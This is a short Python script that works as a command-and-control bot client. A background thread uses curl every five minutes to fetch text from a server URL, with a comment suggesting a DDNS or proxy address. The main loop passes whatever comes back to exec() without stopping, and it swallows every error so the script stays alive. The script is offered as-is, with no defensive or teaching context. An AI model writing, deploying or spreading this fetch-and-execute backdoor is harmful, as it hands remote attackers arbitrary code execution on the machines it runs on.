def getcommand():
    while True:
        global command
        import time
        import subprocess    
        maindns = "http://127.0.0.1/dds/front.txt" #server ip (u can use ddns or proxy system)
        ddns = open("ddns.txt","r")
        try:
            command = subprocess.getoutput(f'curl -s {maindns}')
        except:
            pass
        time.sleep(300)

def main():
    import threading
    threading.Thread(target=getcommand).start()
    while True:
        exec(command)

while True:
    try:
        main()
    except:
        pass    